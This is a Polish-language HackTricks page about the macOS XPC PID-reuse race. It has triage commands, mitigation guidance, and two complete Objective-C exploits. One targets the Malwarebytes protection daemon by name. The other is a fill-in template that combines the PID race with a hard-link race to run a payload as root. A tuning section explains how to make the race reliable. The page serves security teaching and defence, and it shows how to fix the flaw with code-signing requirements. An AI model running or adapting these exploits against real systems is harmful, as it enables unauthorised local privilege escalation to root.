# <span class="translation-source-anchor" id="macos-pid-reuse"></span>Ponowne użycie PID w macOS

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>Ponowne użycie PID

Gdy usługa **XPC** w macOS uwierzytelnia wywołującego, odwołując się do jego **PID** zamiast użyć danych uwierzytelniających powiązanych z odebraną wiadomością, może być podatna na atak polegający na ponownym użyciu PID. Praktyczna metoda nie polega na czekaniu, aż przestrzeń nazw PID się zawinie: atakujący wysyła żądanie XPC i natychmiast wywołuje **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** z `POSIX_SPAWN_SETEXEC`, zastępując obraz procesu atakującego **dozwolonym plikiem binarnym przy zachowaniu PID**.<sup>[[1]](#references)[[2]](#references)</sup>

Jeśli serwer odbiera żądanie, a dopiero potem rozwiązuje ten liczbowy PID do działającego procesu na potrzeby sprawdzenia podpisu kodu, uprawnień, ścieżki lub procesu nadrzędnego, zobaczy proces zastępczy zamiast procesu, który wysłał wiadomość. `POSIX_SPAWN_START_SUSPENDED` utrzymuje zaufany proces zastępczy przy życiu i w stabilnym stanie, gdy serwer przeprowadza weryfikację.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>Co tak naprawdę podlega wyścigowi

Podatna sekwencja to **wyścig TOCTOU dotyczący tożsamości wiadomości**, a nie po prostu „PID-y mogą się powtarzać”:<sup>[[1]](#references)[[2]](#references)</sup>

1. Proces atakującego nawiązuje lub wznawia połączenie XPC i umieszcza żądanie uprzywilejowane w kolejce.
2. Zanim usługa przekształci PID połączenia w `SecCodeRef` lub inny obiekt procesu, atakujący zastępuje obraz tego samego procesu zatwierdzonym plikiem wykonywalnym za pomocą `POSIX_SPAWN_SETEXEC`.
3. Usługa weryfikuje zatwierdzony obraz aktualnie przypisany do tego PID, a następnie obsługuje już umieszczone w kolejce żądanie kontrolowane przez atakującego.

Każdy mostek PID w przepływie danych autoryzacji jest podejrzany: `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid` lub `audit_token_to_pid`, po których następuje `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`, `proc_pidpath`, `NSRunningApplication(processIdentifier:)` lub niestandardowy weryfikator podpisu. Sam PID używany wyłącznie do logowania nie wystarczy; sprawdź, czy wpływa na decyzję o zezwoleniu lub odmowie. Sprawdź też ścieżki obsługi błędów: próba odwołania się najpierw do tokenu audytu, a następnie **przejście w razie niepowodzenia do PID** przywraca ten sam wyścig. Ten wzorzec awaryjny pojawił się w analizie z 2026 roku dotyczącej uprzywilejowanych usług XPC firmy Intego.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>Szybka analiza statyczna i dynamiczna

Zacznij od obsługi połączenia i prześledź każde wywołanie zwracające PID aż do sprawdzania podpisu kodu, uprawnień, ścieżki pliku wykonywalnego lub wersji. Te polecenia pozwalają szybko wstępnie przeanalizować podejrzany program pomocniczy; w plikach binarnych pozbawionych symboli często nadal dostępne są importowane symbole, selektory Objective-C lub ciągi diagnostyczne:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

Podczas kontrolowanego testu ustaw punkt przerwania lub podłącz funkcję przechwytującą zarówno do źródła PID, jak i jego weryfikatora. Trafienie w `xpc_connection_get_pid` lub `-processIdentifier` to tylko wskazówka; przydatnym dowodem jest późniejsze wyszukanie **tej samej liczby całkowitej** po odebraniu żądania. Frida może dodatkowo przechwytywać wywołania weryfikatora właściwego dla aplikacji i uprzywilejowanego selektora, aby sprawdzić, czy selektor zostanie wykonany, gdy wyścig PID zakończy się powodzeniem.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>Przykład exploita

Jeśli znajdziesz funkcję **`shouldAcceptNewConnection`** lub funkcję przez nią wywoływaną, która **wywołuje** **`processIdentifier`** , ale nie wywołuje **`auditToken`**. Najprawdopodobniej oznacza to, że **weryfikuje PID procesu** , a nie token audytu.\
Na przykład na tym obrazie (zaczerpniętym z materiału referencyjnego):<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

Sprawdź ten przykładowy exploit (również zaczerpnięty z materiału referencyjnego), aby zobaczyć dwie jego części:<sup>[[1]](#references)</sup>

- Jedna **uruchamia kilka procesów potomnych**
- **Każdy proces potomny** **wysyła** **ładunek** do usługi XPC, a zaraz po wysłaniu komunikatu wykonuje **`posix_spawn`** .

> [!CAUTION]
> Podczas wyścigu z `fork()` z procesu Objective-C uruchom exploit ze zmienną `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` w środowisku lub osadź znacznik `__objc_fork_ok`:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
Pierwsza opcja wykorzystuje **`NSTasks`** i argument do uruchomienia procesów potomnych w celu wykorzystania RC

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
Ten przykład używa bezpośrednio **`fork`** do uruchamiania **procesów potomnych, które wykorzystują warunek wyścigu PID** , a następnie wykorzystuje **inny warunek wyścigu za pomocą dowiązania twardego:**

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>Zapewnianie powtarzalności wyścigu

Poniższe wskazówki dotyczące dostrajania powtarzają się w działających exploitach wykorzystujących ponowne użycie PID oraz w niedawnych testach uprzywilejowanych programów pomocniczych:<sup>[[1]](#references)[[3]](#references)</sup>

- Wyślij żądanie i natychmiast wywołaj `posix_spawn`; **nie** czekaj na odpowiedź. Żądanie musi już znajdować się w kolejce, gdy serwer wyszukuje PID po podmianie obrazu.
- Używaj razem `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED`. Pierwsza flaga zachowuje PID procesu biorącego udział w wyścigu; druga zapobiega zakończeniu działania lub zmianie stanu prawidłowego procesu docelowego przed walidacją.
- Użyj kilku krótkotrwałych procesów biorących udział w wyścigu i ponawiaj całą sekwencję połączenia/żądania/wykonania. Optymalna liczba zależy od celu; nadmiar procesów potomnych może spowolnić usługę i pogorszyć warunki wyścigu.
- Podmieniony plik musi spełniać **wszystkie** wymagania serwera. Jeśli to możliwe, użyj ponownie pliku binarnego prawidłowego klienta i najpierw sprawdź jego wyznaczone wymaganie za pomocą `codesign -d -r- "/path/to/client.app"`.
- Najpierw wywołaj nieszkodliwy eksportowany selektor lub metodę tylko do odczytu. Dzięki temu można odróżnić skuteczne uwierzytelnienie od skutecznego wykorzystania późniejszego uprzywilejowanego prymitywu.

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>Unikanie obejścia przez PID

W systemie macOS 13+ Foundation udostępnia `-[NSXPCConnection setCodeSigningRequirement:]`. Ustaw wymaganie dotyczące drugiej strony dokładnie raz i **przed** wywołaniem `resume`; nieprawidłowe ciągi wymagań powodują wyjątek (lub krytyczny błąd w Swift), a komunikat od drugiej strony, która nie spełnia wymagania, unieważnia połączenie. Dzięki temu XPC może egzekwować tożsamość kodu drugiej strony bez pobierania PID przez kod aplikacji.<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

W nowoczesnym niskopoziomowym API nasłuchiwania w systemie macOS 26+ funkcja `xpc_listener_set_peer_requirement` stosuje zweryfikowany obiekt `xpc_peer_requirement_t`, gdy nasłuchiwacz jest nieaktywny. XPC odrzuca żądania, które go nie spełniają; sesje drugiej strony utworzone przez nasłuchiwacz **nie** dziedziczą tego wymagania, dlatego należy również ustawić odpowiednie wymaganie dla sesji, gdy uprawniają one do wykonywania uprzywilejowanych operacji.<sup>[[7]](#references)</sup>

> [!WARNING]
> Nie „naprawiaj” tego, kopiując token audytu, a następnie konwertując go z powrotem na PID na potrzeby właściwego wyszukania `SecCode`. Zachowaj tożsamość wyprowadzoną z tokenu audytu aż do podjęcia decyzji o autoryzacji albo używaj interfejsu API wymagań dotyczących peera XPC na całej ścieżce.<sup>[[2]](#references)[[6]](#references)</sup> Interfejsy API tokenu audytu dla całego połączenia mają też odrębną klasę wyścigów, opisaną w [Atak na macOS xpc_connection_get_audit_token](macos-xpc_connection_get_audit_token-attack.md).

## <span class="translation-source-anchor" id="other-examples"></span>Inne przykłady

- [**Intego X9: dlaczego Twój antywirus w macOS nie powinien ufać identyfikatorom PID**](https://blog.quarkslab.com/intego_lpe_macos_2.html) — LPE w uprzywilejowanym pomocniku programu antywirusowego, który uwierzytelniał klientów na podstawie PID.<sup>[[3]](#references)</sup>
- [**Wykorzystanie usługi XPC GOG Galaxy do eskalacji uprawnień w macOS**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Powrót Rootpipe (część II)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Nauka wykorzystywania XPC — część 2: powiedz „nie” PID-owi!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [Nie ufaj PID-owi! Opowieści o prostym błędzie logicznym i o tym, gdzie go znaleźć — Samuel Groß (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: dlaczego Twój antywirus w macOS nie powinien ufać identyfikatorom PID](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [Wykorzystanie usługi XPC GOG Galaxy do eskalacji uprawnień w macOS](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Powrót Rootpipe (część II)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple Developer — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple Developer — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
